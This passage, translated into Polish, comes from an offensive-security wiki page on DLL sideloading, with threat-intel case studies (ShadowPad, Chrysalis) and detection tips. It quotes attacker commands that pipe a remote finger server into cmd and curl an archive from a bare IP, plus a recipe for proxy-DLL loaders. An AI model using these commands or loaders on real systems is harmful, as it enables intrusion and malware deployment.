- Technika ta opiera się na rozpoznawaniu nazw bibliotek DLL przez plik wykonywalny hosta. Jeśli host używa ścieżek bezwzględnych lub flag bezpiecznego ładowania (np. LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), przejęcie ładowania biblioteki DLL może się nie powieść.
- KnownDLLs, SxS i eksportowane funkcje przekazujące wywołania mogą wpływać na kolejność ładowania i trzeba je uwzględnić przy wyborze pliku wykonywalnego hosta oraz zestawu eksportowanych funkcji.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Podpisana triada i zaszyfrowane payloady (studium przypadku ShadowPad)

Check Point opisał, jak Ink Dragon wdraża ShadowPad za pomocą **triady trzech plików**, aby upodobnić się do legalnego oprogramowania, a jednocześnie przechowywać główny payload na dysku w postaci zaszyfrowanej:<sup>[[12]](#references)</sup>

1. **Podpisany plik EXE hosta** – wykorzystywane są pliki dostawców takich jak AMD, Realtek czy NVIDIA (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Atakujący zmieniają nazwę pliku wykonywalnego, aby wyglądał jak plik binarny systemu Windows (na przykład `conhost.exe`), ale podpis Authenticode pozostaje ważny.
2. **Złośliwa biblioteka DLL ładująca payload** – umieszczana obok pliku EXE pod oczekiwaną nazwą (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). Biblioteka DLL jest zwykle plikiem binarnym MFC zaciemnionym za pomocą frameworka ScatterBrain; jej jedynym zadaniem jest znalezienie zaszyfrowanego bloba, odszyfrowanie go i refleksyjne załadowanie ShadowPad do pamięci.
3. **Blob z zaszyfrowanym payloadem** – często przechowywany jako `<name>.tmp` w tym samym katalogu. Po zmapowaniu odszyfrowanego payloadu w pamięci biblioteka ładująca usuwa plik TMP, aby zniszczyć ślady przydatne w analizie śledczej.

Uwagi dotyczące sposobu działania:

* Zmiana nazwy podpisanego pliku EXE (przy zachowaniu oryginalnej nazwy `OriginalFileName` w nagłówku PE) pozwala mu podszywać się pod plik binarny systemu Windows bez utraty podpisu dostawcy. Można więc naśladować praktykę Ink Dragon polegającą na umieszczaniu plików binarnych wyglądających jak `conhost.exe`, które w rzeczywistości są narzędziami AMD/NVIDIA.
* Ponieważ plik wykonywalny nadal jest uznawany za zaufany, w przypadku większości mechanizmów opartych na listach dozwolonych wystarczy umieścić złośliwą bibliotekę DLL obok niego. Skup się na dostosowaniu biblioteki DLL ładującej payload; podpisany plik nadrzędny zazwyczaj można uruchomić bez zmian.
* Deszyfrator ShadowPad wymaga, aby blob TMP znajdował się obok biblioteki ładującej i można było w nim zapisywać, tak aby po zmapowaniu mógł wyzerować plik. Katalog musi pozostać dostępny do zapisu do czasu załadowania payloadu; gdy payload znajdzie się w pamięci, plik TMP można bezpiecznie usunąć, aby ograniczyć ślady operacji.

### <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>Stager wykorzystujący LOLBAS i łańcuch ładowania przez podstawienie biblioteki DLL z archiwum pobieranym etapami (finger → tar/curl → WMI)

Operatorzy łączą ładowanie biblioteki DLL przez podstawienie jej w oczekiwanym miejscu z technikami LOLBAS, dzięki czemu jedynym niestandardowym plikiem na dysku jest złośliwa biblioteka DLL obok zaufanego pliku EXE:<sup>[[1]](#references)</sup>

- **Zdalny program ładujący polecenia (Finger):** Ukryty proces PowerShell uruchamia `cmd.exe /c`, pobiera polecenia z serwera Finger i przekazuje je potokiem do `cmd`:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` pobiera tekst przez TCP/79; `| cmd` wykonuje odpowiedź serwera, umożliwiając operatorom zmianę drugiego etapu po stronie serwera.

- **Wbudowane pobieranie i rozpakowywanie:** Pobiera archiwum z niebudzącym podejrzeń rozszerzeniem, rozpakowuje je i umieszcza plik docelowy do sideloadingu oraz bibliotekę DLL w losowym folderze `%LocalAppData%`:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` ukrywa postęp i podąża za przekierowaniami; `tar -xf` korzysta z wbudowanego w Windows narzędzia tar.

- **Uruchamianie przez WMI/CIM:** Uruchom plik EXE przez WMI, aby dane telemetryczne wskazywały proces utworzony przez CIM, który ładuje bibliotekę DLL znajdującą się w tym samym katalogu:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Działa z plikami wykonywalnymi, które preferują lokalne biblioteki DLL (np. `intelbq.exe`, `nearby_share.exe`); payload (np. Remcos) uruchamia się pod zaufaną nazwą.

- **Wykrywanie:** Generuj alert dla `forfiles`, gdy `/p`, `/m` i `/c` występują razem; poza skryptami administracyjnymi zdarza się to rzadko.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Studium przypadku: dropper NSIS + sideloading biblioteki DLL przez Bitdefender Submission Wizard (Chrysalis)

Podczas niedawnego włamania grupy Lotus Blossom wykorzystano zaufany łańcuch aktualizacji, aby dostarczyć dropper spakowany za pomocą NSIS, który przygotował sideloading biblioteki DLL oraz payloady działające w całości w pamięci.<sup>[[13]](#references)</sup>

Przebieg działania
- `update.exe` (NSIS) tworzy `%AppData%\Bluetooth`, oznacza go jako **HIDDEN**, umieszcza w nim plik `BluetoothService.exe` będący przemianowanym Bitdefender Submission Wizard, złośliwą bibliotekę `log.dll` oraz zaszyfrowany blob `BluetoothService`, a następnie uruchamia plik EXE.
- Plik EXE hosta importuje `log.dll` i wywołuje `LogInit`/`LogWrite`. `LogInit` ładuje blob do pamięci za pomocą mmap; `LogWrite` odszyfrowuje go niestandardowym strumieniem opartym na LCG (stałe **0x19660D** / **0x3C6EF35F**, materiał klucza wyprowadzony z wcześniejszego hasha), nadpisuje bufor jawnym shellcode’em, zwalnia bufory tymczasowe i przekazuje do niego sterowanie.
- Aby uniknąć tablicy IAT, loader wyznacza hashe nazw eksportowanych funkcji, używając **wartości początkowej FNV-1a 0x811C9DC5 + liczby pierwszej 0x1000193**, następnie stosuje mieszanie końcowe w stylu Murmur (**0x85EBCA6B**) i porównuje wyniki z hashami docelowymi z dodaną solą.

Główny shellcode (Chrysalis)
- Odszyfrowuje moduł główny przypominający PE, powtarzając operacje dodawania/XOR/odejmowania z kluczem `gQ2JR&9;` przez pięć przebiegów, a następnie dynamicznie ładuje `Kernel32.dll` → `GetProcAddress`, aby dokończyć rozwiązywanie importów.
- Odtwarza ciągi z nazwami bibliotek DLL w czasie wykonywania przez przekształcenia każdego znaku za pomocą rotacji bitowej i XOR, a następnie ładuje `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Korzysta z drugiego mechanizmu rozwiązywania funkcji, który przechodzi przez **PEB → InMemoryOrderModuleList**, analizuje każdą tablicę eksportów w 4-bajtowych blokach z mieszaniem w stylu Murmur i sięga po `GetProcAddress` tylko wtedy, gdy nie znajdzie hasha.

Osadzona konfiguracja i C2
- Konfiguracja znajduje się w zapisanym na dysku pliku `BluetoothService` pod **offsetem 0x30808** (rozmiar **0x980**) i jest odszyfrowywana algorytmem RC4 z kluczem `qwhvb^435h&*7`, co ujawnia adres URL serwera C2 oraz ciąg User-Agent.
- Beacony budują profil hosta rozdzielany kropkami, dodają na jego początku znacznik `4Q`, a następnie szyfrują go algorytmem RC4 z kluczem `vAuig34%^325hGV` przed wykonaniem `HttpSendRequestA` przez HTTPS. Odpowiedzi są odszyfrowywane algorytmem RC4 i kierowane do obsługi zależnie od znacznika (`4T` powłoka, `4V` uruchomienie procesu, `4W/4X` zapis pliku, `4Y` odczyt/eksfiltracja, `4\\` odinstalowanie, `4` enumeracja dysków/plików oraz warianty transferu porcjami).
- Tryb działania zależy od argumentów wiersza poleceń: brak argumentów = ustanowienie trwałości (usługa/klucz Run) wskazującej na `-i`; `-i` ponownie uruchamia program z `-k`; `-k` pomija instalację i uruchamia payload.

Zaobserwowany alternatywny loader
- Podczas tego samego włamania umieszczono w systemie Tiny C Compiler i uruchomiono `svchost.exe -nostdlib -run conf.c` z `C:\ProgramData\USOShared\`, obok którego znajdował się `libtcc.dll`. Dostarczony przez atakującego kod źródłowy C zawierał osadzony shellcode, który skompilowano i uruchomiono w pamięci bez zapisywania pliku PE na dysku. Odtwórz to za pomocą:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Ten etap kompilacji i uruchomienia oparty na TCC importował `Wininet.dll` w czasie działania i pobierał shellcode drugiego etapu z adresu URL wpisanego na stałe, tworząc elastyczny loader podszywający się pod uruchomienie kompilatora.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Sideloading przy użyciu podpisanego procesu hosta z proxy eksportów i zatrzymaniem wątku hosta

Niektóre łańcuchy sideloadingu DLL uwzględniają **mechanizmy zapewniające stabilność**, dzięki którym prawidłowy proces hosta działa wystarczająco długo, by bez zakłóceń załadować kolejne etapy, zamiast ulec awarii po załadowaniu złośliwej biblioteki DLL.<sup>[[11]](#references)</sup>

Zaobserwowany schemat
- Umieść zaufany plik EXE obok złośliwej biblioteki DLL o oczekiwanej nazwie zależności, takiej jak `version.dll`.
- Złośliwa biblioteka DLL **przekazuje przez proxy każdy oczekiwany eksport** do prawdziwej systemowej biblioteki DLL (na przykład `%SystemRoot%\\System32\\version.dll`), dzięki czemu rozpoznawanie importów nadal się powodzi, a proces hosta działa dalej.
- Po załadowaniu złośliwa biblioteka DLL **modyfikuje punkt wejścia hosta**, tak aby główny wątek trafił do nieskończonej pętli `Sleep`, zamiast zakończyć działanie lub wykonywać ścieżki kodu, które zakończyłyby proces.
- Nowy wątek wykonuje właściwe złośliwe działania: odszyfrowuje nazwę lub ścieżkę biblioteki DLL następnego etapu (często stosuje się RC4/XOR), a następnie uruchamia ją za pomocą `LoadLibrary`.

Dlaczego to ważne
- Zwykłe przekazywanie wywołań DLL przez proxy zachowuje zgodność z API, ale nie gwarantuje, że proces hosta będzie działał wystarczająco długo, by wykonać kolejne etapy.
- Zatrzymanie głównego wątku w `Sleep(INFINITE)` to prosty sposób na utrzymanie podpisanego procesu w pamięci, podczas gdy loader odszyfrowuje dane, przygotowuje kolejne etapy lub inicjuje komunikację sieciową w wątku roboczym.
- Analiza ograniczona do podejrzanego `DllMain` może nie wykryć tego schematu, jeśli istotne działania następują po zmodyfikowaniu punktu wejścia hosta i uruchomieniu dodatkowego wątku.

Minimalny przebieg
1. Skopiuj podpisany plik EXE hosta i ustal, którą bibliotekę DLL znajduje on w katalogu lokalnym.
2. Zbuduj bibliotekę DLL pełniącą funkcję proxy, która eksportuje te same funkcje i przekazuje je do prawidłowej biblioteki DLL.
3. W `DllMain(DLL_PROCESS_ATTACH)` utwórz wątek roboczy.
4. Z tego wątku zmodyfikuj punkt wejścia hosta lub procedurę startową głównego wątku tak, aby wykonywała pętlę opartą na `Sleep`.
5. Odszyfruj nazwę lub konfigurację biblioteki DLL następnego etapu i wywołaj `LoadLibrary` albo ręcznie zmapuj payload.

Wskazówki do wykrywania
- Podpisane procesy ładujące `version.dll` lub podobnie powszechne biblioteki z własnego katalogu aplikacji zamiast z `System32`.
- Modyfikacje pamięci w punkcie wejścia procesu krótko po załadowaniu obrazu, zwłaszcza skoki lub wywołania przekierowane do `Sleep`/`SleepEx`.
- Wątki utworzone przez bibliotekę DLL pełniącą funkcję proxy, które natychmiast wywołują `LoadLibrary` dla drugiej biblioteki DLL o odszyfrowanej nazwie.
- Biblioteki DLL pełniące funkcję proxy dla wszystkich eksportów, umieszczone obok plików wykonywalnych dostawców w katalogach przygotowawczych z prawem zapisu, takich jak `ProgramData`, `%TEMP%` lub ścieżki rozpakowanych archiwów.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Red Canary – Wnioski z analizy zagrożeń: styczeń 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - Eskalacja uprawnień z użyciem TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store - TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: Przechwytywanie ładowania DLL](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Przechwytywanie ładowania DLL w Windows. Prosty przykład w C.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore wdraża nowe złośliwe oprogramowanie wymierzone w Europę](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: gdy przechwytywanie ładowania DLL spotyka narzędzia pomocnicze Windows](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals Process Monitor](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Cyfrowi sobowtórzy: anatomia ewoluujących kampanii podszywania się, które rozpowszechniają Gh0st RAT](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Zbieżne interesy: analiza grup zagrożeń atakujących rząd państwa Azji Południowo-Wschodniej](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Wewnątrz Ink Dragon: sieć przekaźników i mechanizmy działania skrytej operacji ofensywnej](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Backdoor Chrysalis: szczegółowa analiza zestawu narzędzi Lotus Blossom](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno ZipSlip → łańcuch przechwytywania ładowania DLL](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Śledzenie kampanii szpiegowskich irańskiej grupy APT Screening Serpens w 2026 roku](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – element `<appDomainManagerAssembly>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – element `<appDomainManagerType>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – element `<probing>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – element `<bypassTrustedAppStrongNames>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – element `<publisherPolicy>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – element `<requiredRuntime>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Szybcy i wściekli: operacje Nimbus Manticore podczas konfliktu z Iranem](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Akcje zadań](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 atakuje rządy i infrastrukturę krytyczną w Azji Południowo-Wschodniej](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Rekonstrukcja i wykrywanie przechwytywania kolejności wyszukiwania bibliotek DLL w Windows za pomocą Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Tworzenie bibliotek natywnych za pomocą Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Eksporty natywne za pomocą Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Kolejność wyszukiwania bibliotek dołączanych dynamicznie](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – Format PE](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Odkrycie wariantu SectopRAT osadzonego w prawidłowym oprogramowaniu](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Kradzież LIGHTSHOW (część pierwsza)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Operacja FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – NetamLoader: platforma ładowania .NET oparta na XAML](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks przechwytuje mechanizm promocji marki Sogou Input Method](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
